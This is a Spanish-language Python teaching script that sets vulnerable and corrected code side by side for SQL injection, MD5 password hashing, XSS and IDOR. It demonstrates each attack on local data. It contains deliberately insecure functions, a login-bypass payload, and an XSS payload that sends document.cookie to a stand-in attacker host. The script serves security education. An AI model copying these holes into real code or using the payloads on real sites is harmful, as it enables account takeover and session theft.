"""
PROYECTO: Vulnerabilidades OWASP — versión VULNERABLE vs versión CORREGIDA
===========================================================================
Para cada vulnerabilidad el script:
   1) muestra el código inseguro y demuestra el ataque funcionando,
   2) muestra la corrección y demuestra que el mismo ataque ya NO funciona.

Cubre 4 vulnerabilidades (el KPI pedía mínimo 3):
   A. Inyección SQL                      -> OWASP A03:2021 Injection
   B. Hash de contraseñas débil (MD5)    -> OWASP A02:2021 Cryptographic Failures
   C. XSS (script en un comentario)      -> OWASP A03:2021 Injection
   D. IDOR (leer datos de otro usuario)  -> OWASP A01:2021 Broken Access Control

No necesita servidor ni base de datos externa (usa SQLite en memoria).
Cómo ejecutarlo:  python 2_vulnerabilidades_owasp.py
(requiere:  pip install bcrypt)
"""

import hashlib
import html
import sqlite3
import time

import bcrypt


def titulo(texto: str) -> None:
    print("\n" + "=" * 72)
    print(texto)
    print("=" * 72)


# ======================================================================
# A. INYECCIÓN SQL
# ======================================================================
def preparar_db() -> sqlite3.Connection:
    con = sqlite3.connect(":memory:")
    con.execute("CREATE TABLE usuarios (username TEXT, password TEXT, rol TEXT)")
    con.executemany(
        "INSERT INTO usuarios VALUES (?, ?, ?)",
        [("admin", "Admin123!", "admin"), ("juan", "Cliente123!", "cliente")],
    )
    return con


def login_vulnerable(con, username, password):
    # MAL: se pega el texto del usuario DENTRO de la sentencia SQL.
    sql = f"SELECT username, rol FROM usuarios WHERE username = '{username}' AND password = '{password}'"
    return con.execute(sql).fetchone()


def login_corregido(con, username, password):
    # BIEN: consulta parametrizada. El texto del usuario viaja como DATO, nunca como SQL.
    sql = "SELECT username, rol FROM usuarios WHERE username = ? AND password = ?"
    return con.execute(sql, (username, password)).fetchone()


def demo_sql_injection():
    titulo("A. INYECCIÓN SQL  (OWASP A03:2021)")
    con = preparar_db()
    ataque_user = "admin' --"          # el '--' comenta el resto de la consulta
    ataque_pass = "cualquier-cosa"

    print(f"Ataque: usuario = {ataque_user!r}, contraseña = {ataque_pass!r}")
    r1 = login_vulnerable(con, ataque_user, ataque_pass)
    print(f"  VULNERABLE -> {r1}   <- entró como admin SIN conocer la contraseña")
    r2 = login_corregido(con, ataque_user, ataque_pass)
    print(f"  CORREGIDO  -> {r2}   <- el ataque falla")
    assert r1 is not None and r2 is None
    return r1 is not None and r2 is None


# ======================================================================
# B. HASH DÉBIL DE CONTRASEÑAS
# ======================================================================
def demo_hash_debil():
    titulo("B. HASH DE CONTRASEÑAS DÉBIL  (OWASP A02:2021)")
    password = "futbol2024"
    diccionario = ["123456", "password", "qwerty", "futbol2024", "admin", "letmein"]

    # MAL: MD5 sin sal. Es rapidísimo y el mismo password da siempre el mismo hash.
    hash_md5 = hashlib.md5(password.encode()).hexdigest()
    print(f"Hash MD5 guardado en la base de datos: {hash_md5}")
    inicio = time.perf_counter()
    crackeada = next((p for p in diccionario if hashlib.md5(p.encode()).hexdigest() == hash_md5), None)
    print(f"  VULNERABLE -> un atacante con un diccionario la descubre: {crackeada!r} "
          f"({(time.perf_counter() - inicio) * 1000:.3f} ms)")

    # BIEN: bcrypt con sal aleatoria y costo configurable.
    h1 = bcrypt.hashpw(password.encode(), bcrypt.gensalt())
    h2 = bcrypt.hashpw(password.encode(), bcrypt.gensalt())
    print(f"Hash bcrypt #1: {h1.decode()}")
    print(f"Hash bcrypt #2: {h2.decode()}   (misma contraseña, hash distinto por la sal)")
    inicio = time.perf_counter()
    ok = bcrypt.checkpw(password.encode(), h1)
    print(f"  CORREGIDO  -> verificación correcta: {ok} "
          f"({(time.perf_counter() - inicio) * 1000:.0f} ms por intento: lento a propósito,")
    print("                 lo que vuelve impracticables los ataques de diccionario masivos)")
    assert crackeada == password and h1 != h2 and ok
    return True


# ======================================================================
# C. XSS (Cross-Site Scripting)
# ======================================================================
def render_comentario_vulnerable(comentario: str) -> str:
    # MAL: el texto del usuario se inserta tal cual en el HTML.
    return f"<p>Comentario: {comentario}</p>"


def render_comentario_corregido(comentario: str) -> str:
    # BIEN: se "escapa" el texto, así el navegador lo muestra como texto, no lo ejecuta.
    return f"<p>Comentario: {html.escape(comentario)}</p>"


def demo_xss():
    titulo("C. XSS — CROSS-SITE SCRIPTING  (OWASP A03:2021)")
    ataque = '<script>fetch("https://atacante.example/robar?c="+document.cookie)</script>'
    print(f"Comentario malicioso: {ataque}")
    v = render_comentario_vulnerable(ataque)
    c = render_comentario_corregido(ataque)
    print(f"  VULNERABLE -> {v}")
    print("                 (el navegador EJECUTARÍA ese <script> en la sesión de la víctima)")
    print(f"  CORREGIDO  -> {c}")
    print("                 (los < > quedan como &lt; &gt;: se ve como texto inofensivo)")
    assert "<script>" in v and "<script>" not in c
    return True


# ======================================================================
# D. IDOR / CONTROL DE ACCESO ROTO
# ======================================================================
PEDIDOS = {
    1: {"id": 1, "propietario": "juan", "total": 3380000},
    2: {"id": 2, "propietario": "maria", "total": 890000},
}


def ver_pedido_vulnerable(usuario_actual: str, pedido_id: int):
    # MAL: solo comprueba que el pedido exista, no de quién es.
    return PEDIDOS.get(pedido_id)


def ver_pedido_corregido(usuario_actual: str, pedido_id: int, rol: str = "cliente"):
    # BIEN: además comprueba que el pedido pertenezca al usuario (o que sea admin).
    pedido = PEDIDOS.get(pedido_id)
    if pedido is None or (rol != "admin" and pedido["propietario"] != usuario_actual):
        return None
    return pedido


def demo_idor():
    titulo("D. IDOR — CONTROL DE ACCESO ROTO  (OWASP A01:2021)")
    print("juan (autenticado) cambia el número en la URL: /pedidos/1 -> /pedidos/2")
    r1 = ver_pedido_vulnerable("juan", 2)
    print(f"  VULNERABLE -> {r1}   <- juan ve el pedido de maria")
    r2 = ver_pedido_corregido("juan", 2)
    print(f"  CORREGIDO  -> {r2}   <- acceso denegado (se responde como 'no existe')")
    assert r1 is not None and r2 is None
    return True


if __name__ == "__main__":
    resultados = {
        "A. Inyección SQL (A03)": demo_sql_injection(),
        "B. Hash débil MD5 (A02)": demo_hash_debil(),
        "C. XSS (A03)": demo_xss(),
        "D. IDOR / Access Control (A01)": demo_idor(),
    }
    titulo("RESUMEN")
    for nombre, ok in resultados.items():
        print(f"  {'OK ' if ok else 'FALLÓ'}  {nombre}: vulnerabilidad demostrada y corregida")
